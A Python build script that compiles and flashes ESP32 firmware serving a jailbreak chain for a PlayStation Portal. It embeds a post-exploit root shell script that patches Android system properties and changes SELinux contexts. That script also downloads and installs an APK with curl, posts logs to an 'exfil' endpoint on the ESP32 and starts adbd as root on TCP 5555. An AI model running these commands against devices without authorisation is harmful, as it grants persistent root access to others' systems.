#!/usr/bin/env python3
"""One-command build (+ optional flash) of the ESP32-WROOM-32 firmware.

    python tools/build_and_flash.py --port COM3      # build + flash (Windows)
    python tools/build_and_flash.py --no-flash       # build only
    python tools/build_and_flash.py --apk --port COM3 # also bundle Vulcan APK
    python tools/build_and_flash.py --fw73 --port COM3 # Portal FW 7.3.0 chain
    python tools/build_and_flash.py --fw73 --apk --port COM3 # FW 7.3.0 + APK
    python tools/build_and_flash.py --fw73 --adb-root --port COM3 # FW 7.3.0 + root ADB
    python tools/build_and_flash.py --target esp32c3 # alternate target

Pipeline:
  1. tools/make_certs.py        -> certs/ (fresh 365-day leaf per build)
  2. (default)  embed www/ (injecting local ~/.android/adbkey.pub)
     (--apk)    stage build/www_variant/ using prebuilt root_adb_payload_apk.js
                and patched ROOT_DEX_SIZE; can be combined with --fw73, in
                which case the 7_3_0_WIP staging is used and the launcher
                install step is included in rc.sh
     (--fw73)   stage build/www_fw73/ from 7_3_0_WIP (Portal FW 7.3.0),
                with the local ADB key and ESP32 exfil endpoint substituted;
                without --apk the launcher install is skipped
     (--adb-root) with --fw73: patch ro.debuggable=1 in RAM and start adbd
                as root (uid 0) on TCP 5555 (RAM-only; default unchanged)
  3. tools/make_web_content.py  -> main/generated/web_content.{c,h}
  4. Configure & build firmware (target: esp32 by default)
  5. Flash firmware             (unless --no-flash)
  6. (--apk) esptool write_flash 0x300000 <apk>

APK pin: Vulcan v0.37.1 from
https://github.com/krishnanunnir/vulcan-launcher/releases/tag/v0.37.1,
verified against the release's SHA256SUMS and the pinned SHA-256 below.
Pass --apk-path to use a local file instead of downloading (still verified).

Supports standard ESP-IDF installations (IDF_PATH / ~/esp/esp-idf /
C:\\Espressif) as well as PlatformIO's bundled ESP-IDF (~/.platformio).
"""
from __future__ import annotations

import argparse
import base64
import gzip
import hashlib
import os
import re
import shutil
import subprocess
import sys
import urllib.request
from dataclasses import dataclass
from pathlib import Path

HERE = Path(__file__).resolve().parent          # tools/
PROJ = HERE.parent                              # project root
REPO = PROJ                                     # standalone repo root

DEFAULT_TARGET = "esp32"

VULCAN_VERSION = "v0.37.1"
VULCAN_BASE = (f"https://github.com/krishnanunnir/vulcan-launcher"
               f"/releases/download/{VULCAN_VERSION}")
VULCAN_APK_URL = f"{VULCAN_BASE}/vulcan-launcher.apk"
VULCAN_SUMS_URL = f"{VULCAN_BASE}/SHA256SUMS"
VULCAN_SHA256 = ("34367f055229ee9255186e8de9e588a142f1c1900834c71e0b0f41932d96184e")

APK_PARTITION_OFFSET = 0x300000

# rcLines snippet injected by --fw73 --adb-root: patch ro.debuggable=1 in the
# build_prop property area before adbd is restarted. The value byte sits 92
# bytes before the name field; the O > 100 and current-byte == "0" checks keep
# the write idempotent and safe if the property-area layout differs.
_RO_DEBUGGABLE_PATCH_RC = r'''          "F=/dev/__properties__/u:object_r:build_prop:s0",
          "O=$(grep -a -b -o ro.debuggable $F | head -1 | cut -d: -f1)",
          "case $O in ''|*[!0-9]*) O=0;; esac",
          "if [ $O -gt 100 ] && [ \"$(dd if=$F bs=1 skip=$((O-92)) count=1 2>/dev/null)\" = 0 ]; then printf 1 | dd of=$F bs=1 seek=$((O-92)) conv=notrunc 2>/dev/null; fi",
'''

CACHE = PROJ / ".cache"
BUILD_DIR = PROJ / "build"
FW73_DIR = PROJ / "7_3_0_WIP"


@dataclass
class IdfEnv:
    mode: str                 # "idf_py" or "cmake"
    python_exe: str
    env: dict[str, str]
    idf_py_cmd: list[str] | None = None


def run(cmd, env=None, **kw) -> None:
    print("+", " ".join(str(x) for x in cmd), flush=True)
    subprocess.run([str(x) for x in cmd], check=True, env=env, **kw)


def _ensure_space_free_pio(pio: Path) -> Path:
    """On Windows, CMake/Ninja converts compiler paths containing spaces into
    8.3 short names (e.g. XT8994~1.EXE), which breaks xtensa-esp32-elf-gcc's
    XTENSA_GNU_CONFIG vs -dynconfig check. A local NTFS junction avoids spaces
    without requiring administrator privileges."""
    if sys.platform != "win32" or " " not in str(pio):
        return pio
    CACHE.mkdir(exist_ok=True)
    link = CACHE / "_pio"
    if not link.exists():
        subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(pio)],
                       check=True, stdout=subprocess.DEVNULL)
    return link


def _ensure_pio_esptool(py_exe: Path, env: dict[str, str]) -> None:
    """ESP-IDF 6.1 requires esptool>=5.0, while PlatformIO may ship v4 or lack
    pyserial inside its .espidf venv. Install into project-local .cache/pydeps
    so the global PlatformIO environment stays untouched."""
    pydeps = CACHE / "pydeps"
    existing_pp = env.get("PYTHONPATH", "")
    env["PYTHONPATH"] = (f"{pydeps}{os.pathsep}{existing_pp}"
                         if existing_pp else str(pydeps))
    probe = subprocess.run(
        [str(py_exe), "-c",
         "import esptool, serial; "
         "assert int(esptool.__version__.split('.')[0]) >= 5"],
        env=env, capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    if probe.returncode == 0:
        return
    pydeps.mkdir(parents=True, exist_ok=True)
    print("installing isolated esptool>=5.0 into .cache/pydeps ...")
    run([py_exe, "-m", "pip", "install", "--quiet",
         "--target", str(pydeps), "esptool>=5.0"])


def _discover_platformio_idf() -> IdfEnv | None:
    """Detect PlatformIO's bundled ESP-IDF and toolchain."""
    raw_pio = Path.home() / ".platformio"
    if not (raw_pio / "packages" / "framework-espidf" / "tools" / "idf.py").is_file():
        return None

    pio = _ensure_space_free_pio(raw_pio)
    pkgs = pio / "packages"
    idf_dir = pkgs / "framework-espidf"

    penv_candidates = sorted((pio / "penv").glob(".espidf-*"), reverse=True)
    py_exe = None
    for penv in penv_candidates:
        cand = penv / ("Scripts" if sys.platform == "win32" else "bin") / (
            "python.exe" if sys.platform == "win32" else "python"
        )
        if cand.is_file():
            py_exe = cand
            break
    if py_exe is None:
        return None

    extra_paths = [
        py_exe.parent,
        pkgs / "tool-cmake" / "bin",
        pkgs / "tool-ninja",
        pkgs / "toolchain-xtensa-esp-elf" / "bin",
        pkgs / "toolchain-riscv32-esp" / "bin",
        pkgs / "toolchain-esp32ulp" / "bin",
        pkgs / "tool-xtensa-esp-elf-gdb" / "bin",
        pkgs / "tool-riscv32-esp-elf-gdb" / "bin",
        pkgs / "tool-mconf",
        idf_dir / "tools",
    ]
    env = os.environ.copy()
    env["IDF_PATH"] = str(idf_dir)
    env["IDF_PYTHON_ENV_PATH"] = str(py_exe.parent.parent)
    rom_elfs = pkgs / "tool-esp-rom-elfs"
    if rom_elfs.is_dir():
        env["ESP_ROM_ELF_DIR"] = str(rom_elfs)
    existing = [str(p) for p in extra_paths if p.is_dir()]
    env["PATH"] = os.pathsep.join(existing + [env.get("PATH", "")])

    _ensure_pio_esptool(py_exe, env)
    return IdfEnv(mode="cmake", python_exe=str(py_exe), env=env)


def resolve_idf_env() -> IdfEnv:
    """Locate a working ESP-IDF environment (standard IDF_PATH or PlatformIO)."""
    idf_path = os.environ.get("IDF_PATH")
    if idf_path:
        idf_py = Path(idf_path) / "tools" / "idf.py"
        if idf_py.is_file():
            cmd = ([sys.executable, str(idf_py)] if sys.platform == "win32"
                   else (["idf.py"] if shutil.which("idf.py")
                         else [sys.executable, str(idf_py)]))
            return IdfEnv(mode="idf_py", python_exe=sys.executable,
                          env=os.environ.copy(), idf_py_cmd=cmd)

    if sys.platform != "win32":
        candidates = [Path(idf_path)] if idf_path else []
        candidates += [Path.home() / "esp" / "esp-idf",
                       Path.home() / "esp" / "esp-idf-master"]
        for cand in candidates:
            export = cand / "export.sh"
            if export.exists():
                inner = " ".join([sys.executable, str(HERE / "build_and_flash.py"),
                                  *sys.argv[1:]])
                os.execvp("bash", ["bash", "-c",
                                   f"source {export} >/dev/null && exec {inner}"])

    pio_idf = _discover_platformio_idf()
    if pio_idf is not None:
        print(f"using PlatformIO ESP-IDF at {pio_idf.env['IDF_PATH']}")
        return pio_idf

    sys.exit(
        "ESP-IDF not found. Activate your ESP-IDF environment (export.ps1 / "
        "export.bat / export.sh), set IDF_PATH, or install PlatformIO ESP-IDF."
    )


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def get_apk(apk_path: str | None) -> Path:
    """Return a verified local path to the launcher APK."""
    if apk_path:
        apk = Path(apk_path)
    else:
        CACHE.mkdir(exist_ok=True)
        apk = CACHE / "vulcan-launcher.apk"
        if not apk.exists():
            print(f"downloading Vulcan {VULCAN_VERSION} ...")
            urllib.request.urlretrieve(VULCAN_APK_URL, apk)

    got = sha256_file(apk)
    if got != VULCAN_SHA256:
        sys.exit(f"APK sha256 mismatch!\n  want {VULCAN_SHA256}\n  got  {got}\n"
                 f"  ({apk})")
    if not apk_path:
        try:
            sums = urllib.request.urlopen(VULCAN_SUMS_URL, timeout=30).read().decode()
            upstream = sums.split()[0]
            if upstream != VULCAN_SHA256:
                print(f"WARNING: upstream SHA256SUMS ({upstream}) differs from "
                      f"the pinned hash; trusting the pin.")
        except Exception as e:  # noqa: BLE001 - network hiccup must not block
            print(f"NOTE: could not fetch upstream SHA256SUMS ({e}); "
                  f"pin verified locally.")
    print(f"APK ok: {apk} ({apk.stat().st_size} bytes)")
    return apk


def stage_apk_variant() -> tuple[Path, int]:
    """Stage build/www_variant using prebuilt www/root_adb_payload_apk.js;
    return (staged dir, dex size)."""
    variant = BUILD_DIR / "www_variant"
    variant.mkdir(parents=True, exist_ok=True)

    apk_payload = REPO / "www" / "root_adb_payload_apk.js"
    if not apk_payload.is_file():
        sys.exit(f"missing prebuilt APK payload: {apk_payload}")

    payload_text = apk_payload.read_text(encoding="utf-8")
    m = re.search(r"\((\d+)\s+bytes\s+uncompressed\)", payload_text)
    if not m:
        sys.exit("could not parse dex size from www/root_adb_payload_apk.js")
    dex_size = int(m.group(1))

    shutil.copyfile(apk_payload, variant / "root_adb_payload.js")
    for name in ("index.html", "v8prim.js", "root_adb.js", "root_ui.js"):
        shutil.copyfile(REPO / "www" / name, variant / name)

    rjs = variant / "root_adb.js"
    text = rjs.read_text(encoding="utf-8")
    patched, n = re.subn(r"(ROOT_DEX_SIZE\s*=\s*)\d+", rf"\g<1>{dex_size}",
                         text, count=1)
    if n != 1:
        sys.exit("ROOT_DEX_SIZE not found in www/root_adb.js")
    rjs.write_text(patched, encoding="utf-8")
    print(f"staged {variant} (ROOT_DEX_SIZE -> {dex_size})")
    return variant, dex_size


def stage_fw73_variant(with_apk: bool = False, adb_root: bool = False,
                       adbkey: str | Path | None = None) -> Path:
    """Stage build/www_fw73 from 7_3_0_WIP for Portal firmware 7.3.0.

    The stock www/ chain targets 5.1.0 (and likely 6.x); running it on a
    7.3.0 Portal launches the wrong RootAdb DEX. This staging copies the
    proven v267 web assets and adapts the two environment-specific bits:
    the payload's hardcoded ADB key becomes __ADB_PUB_KEY__ (injected by
    make_web_content.py from ~/.android/adbkey.pub) and the diagnostic
    exfil URL http://192.168.137.1/rb (the old Windows-hotspot gateway)
    becomes http://192.168.4.1/rb (this ESP32).

    When with_apk is true, replaces rcLines with the launcher bring-up
    script that downloads /launcher.apk from this ESP32. Without it the
    launcher partition is not written, so the original ADB-only rcLines
    from 7_3_0_WIP is kept and /launcher.apk is never requested. Returns
    the staged dir.

    When adb_root is true, also injects the runtime ro.debuggable=1
    build_prop patch before re-arming adbd (and sets service.adb.root=1
    in the with_apk path) so the respawned adbd runs as uid 0.

    When adbkey is provided, replaces the staged payload's __ADB_PUB_KEY__
    placeholder with that public key (used by direct consumers such as
    Q-HEN's qhen_serve, which do not run make_web_content.py)."""
    # Refuse to stage a payload that is out of sync with the checked-in
    # stage1/2 binaries: a hand-edit to dexGzipB64 (or an s2 binary not
    # rebuilt from myroot_v267_final.c) would be silently reverted the next
    # time patch_dex.py runs. patch_dex.py --check verifies without writing.
    sync = subprocess.run(
        [sys.executable, str(FW73_DIR / "patch_dex.py"), "--check"],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    if sync.returncode != 0:
        msg = (sync.stdout + sync.stderr).strip() or "check failed"
        sys.exit(f"FW 7.3.0 payload/source mismatch:\n{msg}")
    print("fw73: " + ((sync.stdout + sync.stderr).strip() or "payload sync OK"))

    variant = BUILD_DIR / "www_fw73"
    variant.mkdir(parents=True, exist_ok=True)

    names = ("index.html", "v8prim.js", "root_adb.js", "root_ui.js",
             "root_adb_payload.js")
    for name in names:
        src = FW73_DIR / name
        if not src.is_file():
            sys.exit(f"missing FW 7.3.0 web asset: {src}")
        shutil.copyfile(src, variant / name)

    payload_path = variant / "root_adb_payload.js"
    payload_text = payload_path.read_text(encoding="utf-8")
    m = re.search(r'dexGzipB64:\s*"([^"]*)"', payload_text)
    if not m:
        sys.exit("dexGzipB64 not found in 7_3_0_WIP/root_adb_payload.js")
    try:
        dex_size = len(gzip.decompress(base64.b64decode(m.group(1))))
    except Exception as e:  # noqa: BLE001 - report as a build error
        sys.exit(f"FW 7.3.0 payload DEX does not decode: {e}")

    rjs = variant / "root_adb.js"
    rtext = rjs.read_text(encoding="utf-8")
    dm = re.search(r"ROOT_DEX_SIZE\s*=\s*(\d+)", rtext)
    if not dm:
        sys.exit("ROOT_DEX_SIZE not found in 7_3_0_WIP/root_adb.js")
    if int(dm.group(1)) != dex_size:
        sys.exit(f"FW 7.3.0 ROOT_DEX_SIZE mismatch: js={dm.group(1)} "
                 f"payload dex={dex_size} bytes")

    # The checked-in payload carries the original developer's ADB key.
    # Swap it for the placeholder so the builder's local key is injected.
    payload_text, n = re.subn(r'adbPubKey:\s*"[^"]*"',
                              'adbPubKey: "__ADB_PUB_KEY__"',
                              payload_text, count=1)
    if n != 1:
        sys.exit("adbPubKey not found in 7_3_0_WIP/root_adb_payload.js")
    if adbkey is not None:
        key_path = Path(adbkey).expanduser()
        if not key_path.is_file():
            sys.exit(f"ADB public key not found at {key_path}")
        key_parts = key_path.read_text(encoding="utf-8").strip().split()
        key_str = f"{key_parts[0]} adb@host" if key_parts else ""
        if "__ADB_PUB_KEY__" not in payload_text:
            sys.exit("__ADB_PUB_KEY__ placeholder not found in staged payload")
        payload_text = payload_text.replace("__ADB_PUB_KEY__", key_str, 1)
    payload_path.write_text(payload_text, encoding="utf-8")

    if with_apk:
        # Launcher bring-up in rc.sh: the patched child command ends with
        # `sh rc.sh` (see 7_3_0_WIP payload), executed as root after the ADB
        # steps. Flip ro.vendor.disable.forbid_installapk to 1 in the property
        # area (byte at leaf-name offset+24, located dynamically), fetch the
        # launcher APK into /data/local/tmp (pm refuses app-data paths), install
        # and start it, then re-arm ADB (service.adb.tcp.port in adbd context +
        # ctl.restart adbd in usbd context) so adbd stays listening on TCP 5555.
        new_rc = '''var rcLines = [
          "#!/system/bin/sh",
          "echo -n u:r:shell:s0 > /proc/self/attr/current",
          "unset CLASSPATH",
          "export PATH=/system/bin:/system/xbin:/vendor/bin:$PATH",
          "D=/data/user/0/com.playstation.qlite.qmaster",
          "P=$D/pm.out",
          "L=/data/local/tmp/l.apk",
          "F=/dev/__properties__/u:object_r:vendor_audio_prop:s0",
          "O=$(grep -a -b -o forbid_installapk $F | head -1 | cut -d: -f1)",
          "case $O in ''|*[!0-9]*) O=0;; esac",
          "if [ $O -gt 3000 ] && [ $O -lt 3600 ]; then printf 1|dd of=$F bs=1 seek=$((O+24)) conv=notrunc; fi",
          "echo FORBID=$(getprop ro.vendor.disable.forbid_installapk) > $P",
          "i=0; until cmd package list packages >/dev/null 2>&1 || [ $i -ge 15 ]; do sleep 1; i=$((i+1)); done",
          "rm -f $L; curl -s -o $L http://192.168.4.1/launcher.apk; R=$?; chmod 644 $L 2>/dev/null",
          "S=$(wc -c < $L 2>/dev/null); echo DLRC=$R SIZE=$S >> $P",
          "R=1; i=0; while [ $R -ne 0 ] && [ $i -lt 3 ]; do pm install -r -g $L >> $P 2>&1; R=$?; i=$((i+1)); if [ $R -ne 0 ]; then sleep 2; fi; done; echo PMRC=$R >> $P; chmod 644 $P",
          "curl -s --data-binary @$P http://192.168.4.1/rb >/dev/null 2>&1",
          "if [ $R -ne 0 ]; then cmd package install -r -g -S $S < $L >> $P 2>&1; echo CMDRC=$? >> $P; chmod 644 $P; curl -s --data-binary @$P http://192.168.4.1/rb >/dev/null 2>&1; fi",
          "echo INSTALLED=$(pm path dev.vulcanlauncher 2>/dev/null | head -1) >> $P; chmod 644 $P",
          "am start -n dev.vulcanlauncher/dev.vulcanlauncher.MainActivity >> $P 2>&1; echo AMRC=$? >> $P; chmod 644 $P",
          "curl -s --data-binary @$P http://192.168.4.1/rb >/dev/null 2>&1",
          "echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555",
          "echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd; sleep 1"
        ];'''
        if adb_root:
            rearm_old = '          "echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555",\n'
            rearm_new = (
                _RO_DEBUGGABLE_PATCH_RC +
                '          "echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555;setprop service.adb.root 1",\n'
            )
            if rearm_old not in new_rc:
                sys.exit("re-arm line not found in FW 7.3.0 --apk rcLines")
            new_rc = new_rc.replace(rearm_old, rearm_new, 1)
        rtext, n = re.subn(r"var rcLines = \[.*?\];", new_rc, rtext, count=1,
                           flags=re.S)
        if n != 1:
            sys.exit("rcLines block not found in 7_3_0_WIP/root_adb.js")
        print("fw73: rc.sh flips forbid_installapk, installs (pm + cmd -S fallback) and opens the launcher")
    else:
        # No --apk/--apk-path: the launcher partition stays unwritten, so
        # keep the original 7_3_0_WIP rcLines instead of fetching a launcher
        # APK that would 404 from /launcher.apk.
        if adb_root:
            anchor = '          "# Re-arm adbd AFTER the ro.debuggable=1 patch (if any)",\n'
            if anchor not in rtext:
                sys.exit("re-arm block not found in 7_3_0_WIP/root_adb.js")
            rtext = rtext.replace(anchor, _RO_DEBUGGABLE_PATCH_RC + anchor, 1)
        print("fw73: no --apk/--apk-path; keeping ADB-only rc.sh (launcher install skipped)")
    if adb_root:
        print("fw73: adb_root enabled: patch ro.debuggable=1 in RAM before adbd re-arm (uid=0 on TCP 5555)")

    # Write rc.sh in chunks: runShellCmd truncates at 0x700 chars, and the
    # launcher rc.sh (wait/retry lines) can exceed that in a single printf.
    rc_chunk_new = r'''        var rcParts = [], rcCur = "/system/bin/toybox printf '%s\\n'";
        for (var ri = 0; ri < rcLines.length; ri++) {
          var rq = " '" + rcLines[ri].replace(/'/g, "'\\''") + "'";
          if (rcCur.length + rq.length > 1700) {
            rcParts.push(rcCur);
            rcCur = "/system/bin/toybox printf '%s\\n'";
          }
          rcCur += rq;
        }
        rcParts.push(rcCur);
        var rcRes = null;
        for (var pi = 0; pi < rcParts.length; pi++) {
          rcRes = runShellCmd(rcParts[pi] + (pi ? " >> " : " > ") + D + "/rc.sh", tag + "RC" + pi);
          if (!rcRes || rcRes.err || rcRes.exit !== 0) break;
        }
        if (rcRes && !rcRes.err && rcRes.exit === 0)
          rcRes = runShellCmd("chmod 755 " + D + "/rc.sh", tag + "RCX");
        sync("root.rc", "wrote=" + (rcRes ? (rcRes.exit + "_" + rcRes.size) : "null"));
'''
    rtext, n = re.subn(r"\n        var rcWrite = .*?sync\(\"root\.rc\".*?\);\n",
                       lambda _m: "\n" + rc_chunk_new, rtext, count=1, flags=re.S)
    if n != 1:
        sys.exit("rcWrite block not found in 7_3_0_WIP/root_adb.js")
    print("fw73: rc.sh writer chunked (runShellCmd 0x700 limit)")

    if with_apk:
        # Slim post-launch JS: rc.sh already installs/opens Vulcan, re-arms
        # ADB and exfiltrates pm.out/rc_out via /rb. Cutting the ~60
        # post-exploit runShellCmd diagnostics reduces GPU/WebView stress
        # (the WebView often freezes on "Jailbreaking" after the exploit).
        slim = '''/* Slim post-launch: rc.sh (root child) handles Vulcan, ADB re-arm and
           /rb telemetry. Keep JS work minimal so the WebView survives. */
        runShellCmd("sleep 12", tag + "W");
        var mS2 = runShellCmd("grep -q S2 " + D + "/rb.log 2>/dev/null", tag + "MS");
        var mFK = runShellCmd("grep -q FK " + D + "/rb.log 2>/dev/null", tag + "MFK");
        var mSID = runShellCmd("grep -q SID " + D + "/rb.log 2>/dev/null", tag + "MI");
        var pRC0 = runShellCmd("grep -q 'uid=0' " + D + "/rc_out.txt 2>/dev/null", tag + "P0");
        var pOK = runShellCmd("grep -q 'Success' " + D + "/pm.out 2>/dev/null", tag + "PS");
        var pPort = runShellCmd("getprop service.adb.tcp.port | grep -q 5555", tag + "PP");
        sync("root.markers", "s2=" + mS2.exit + " fk=" + mFK.exit + " sid=" + mSID.exit +
             " uid0=" + pRC0.exit + " success=" + pOK.exit + " port=" + pPort.exit);
'''
        rtext, n = re.subn(r"/\* Poll: wait for DEX stage2.*?sync\(\"root\.usbadb\",[^;]*\);\n",
                           lambda _m: slim, rtext, count=1, flags=re.S)
        if n != 1:
            sys.exit("post-launch diagnostics block not found in 7_3_0_WIP/root_adb.js")
        print("fw73: slim post-launch diagnostics (rc.sh /rb telemetry is primary)")

    # Diagnostic exfil target: Windows hotspot -> this ESP32 (see /rb sink).
    rtext, n = re.subn(r"http://192\.168\.137\.1:80/rb",
                       "http://192.168.4.1/rb", rtext)
    rjs.write_text(rtext, encoding="utf-8")
    if n:
        print(f"fw73: pointed {n} exfil URL(s) at http://192.168.4.1/rb")

    print(f"staged {variant} (fw73 DEX {dex_size} B, local adbkey injected)")
    return variant


def current_sdkconfig_target() -> str | None:
    sdkconfig = PROJ / "sdkconfig"
    if not sdkconfig.is_file():
        return None
    m = re.search(r'^CONFIG_IDF_TARGET="([^"]+)"',
                  sdkconfig.read_text(encoding="utf-8", errors="ignore"),
                  re.M)
    return m.group(1) if m else None


def find_port(idf: IdfEnv) -> str | None:
    if sys.platform == "win32":
        probe = subprocess.run(
            [idf.python_exe, "-c",
             "import serial.tools.list_ports as lp; "
             "print('\\n'.join(p.device for p in lp.comports() "
             "if 'BTHENUM' not in (p.hwid or '').upper() "
             "and 'bluetooth' not in (p.description or '').lower()))"],
            env=idf.env, capture_output=True, text=True, encoding="utf-8", errors="replace",
        )
        ports = [p.strip() for p in probe.stdout.splitlines() if p.strip()]
        if len(ports) == 1:
            return ports[0]
        if ports:
            print("multiple serial ports found, pass --port explicitly:")
            for p in ports:
                print("  ", p)
        return None
    import glob
    cands = [p for p in sorted(glob.glob("/dev/cu.*") + glob.glob("/dev/ttyUSB*")
                               + glob.glob("/dev/ttyACM*"))
             if "Bluetooth" not in p and "debug" not in p.lower()]
    if len(cands) == 1:
        return cands[0]
    if not cands:
        return None
    print("multiple serial ports found, pass --port explicitly:")
    for c in cands:
        print("  ", c)
    return None


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default=DEFAULT_TARGET,
                    help=f"ESP-IDF target chip (default: {DEFAULT_TARGET})")
    ap.add_argument("--apk", action="store_true",
                    help="bundle the Vulcan launcher (verified download) and "
                         "flash it to 0x300000; combined with --fw73 it uses "
                         "the 7_3_0_WIP web staging and enables the launcher "
                         "install step, otherwise the with-apk DEX variant")
    ap.add_argument("--apk-path", default=None,
                    help="use this local APK instead of downloading (still "
                         "sha256-verified, implies --apk)")
    ap.add_argument("--fw73", action="store_true",
                    help="build the Portal FW 7.3.0 web variant from "
                         "7_3_0_WIP/ instead of the default FW 5.1.0/6.x www/ "
                         "(combine with --apk/--apk-path to flash and install "
                         "the Vulcan launcher)")
    ap.add_argument("--adb-root", action="store_true",
                    help="with --fw73, patch ro.debuggable=1 in RAM and start "
                         "adbd as root (uid 0) on TCP 5555 (RAM-only; default off)")
    ap.add_argument("--port", default=None, help="serial port to flash (e.g. COM3)")
    ap.add_argument("--no-flash", action="store_true", help="build only")
    ap.add_argument("--adbkey", default=None,
                    help="adb public key for the variant DEX payload "
                         "(default: ~/.android/adbkey.pub)")
    args = ap.parse_args()
    if args.adb_root and not args.fw73:
        ap.error("--adb-root requires --fw73")

    idf = resolve_idf_env()

    # 1. Fresh TLS leaf.
    run([sys.executable, HERE / "make_certs.py"])

    # 2./3. Web content. With --apk/--apk-path, verify the APK up front so a
    # bad download fails before any build work. --fw73 selects the 7_3_0_WIP
    # staging whether or not the APK is bundled; when --apk is present the
    # staged rc.sh fetches /launcher.apk from this ESP32 and step 6 writes the
    # APK to 0x300000.
    apk = None
    web_cmd = [sys.executable, HERE / "make_web_content.py"]
    if args.adbkey:
        web_cmd += ["--adbkey", args.adbkey]
    if args.fw73:
        if args.apk or args.apk_path:
            apk = get_apk(args.apk_path)
        variant = stage_fw73_variant(with_apk=apk is not None, adb_root=args.adb_root,
                                     adbkey=args.adbkey)
        run(web_cmd + ["--www", str(variant)])
    elif args.apk or args.apk_path:
        apk = get_apk(args.apk_path)
        variant, _ = stage_apk_variant()
        run(web_cmd + ["--www", variant])
    else:
        run(web_cmd)

    # 4. Firmware build (set-target / configure on first run or target switch).
    target_changed = current_sdkconfig_target() != args.target
    if idf.mode == "idf_py":
        assert idf.idf_py_cmd is not None
        if target_changed:
            run(idf.idf_py_cmd + ["-C", PROJ, "set-target", args.target], env=idf.env)
        run(idf.idf_py_cmd + ["-C", PROJ, "build"], env=idf.env)
    else:
        if target_changed:
            sdkconfig = PROJ / "sdkconfig"
            if sdkconfig.exists():
                sdkconfig.unlink()
            if (BUILD_DIR / "CMakeCache.txt").exists():
                shutil.rmtree(BUILD_DIR)
        if not (BUILD_DIR / "build.ninja").exists():
            run(["cmake", "-S", PROJ, "-B", BUILD_DIR, "-G", "Ninja",
                 f"-DIDF_TARGET={args.target}",
                 f"-DPYTHON={idf.python_exe}",
                 "-DPYTHON_DEPS_CHECKED=1"], env=idf.env)
        run(["cmake", "--build", BUILD_DIR], env=idf.env)

    if args.no_flash:
        suffix = ""
        if args.fw73:
            suffix += " --fw73"
        if args.adb_root:
            suffix += " --adb-root"
        if args.apk or args.apk_path:
            suffix += " --apk"
            if args.apk_path:
                suffix += f" --apk-path {args.apk_path}"
        print(f"\nbuild complete for {args.target} (--no-flash). Flash with:")
        print(f"  python tools/build_and_flash.py --target {args.target}{suffix} --port <port>")
        return

    # 5. Flash firmware.
    port = args.port or find_port(idf)
    if not port:
        sys.exit("no serial port found; connect the board or pass --port (e.g. --port COM3)")
    if idf.mode == "idf_py":
        assert idf.idf_py_cmd is not None
        run(idf.idf_py_cmd + ["-C", PROJ, "-p", port, "flash"], env=idf.env)
    else:
        run([idf.python_exe, "-m", "esptool", "--chip", args.target,
             "-p", port, "-b", "460800", "write-flash", "@flash_args"],
            env=idf.env, cwd=BUILD_DIR)

    # 6. Launcher APK into its own partition (already verified in step 2).
    if apk is not None:
        run([idf.python_exe, "-m", "esptool", "--chip", args.target,
             "-p", port, "-b", "460800", "write-flash",
             hex(APK_PARTITION_OFFSET), apk],
            env=idf.env)

    print("\ndone. Join the 'PSPortalJailbreak' WiFi network from the Portal "
          "and run the jailbreak from its System Software Update screen.")


if __name__ == "__main__":
    main()
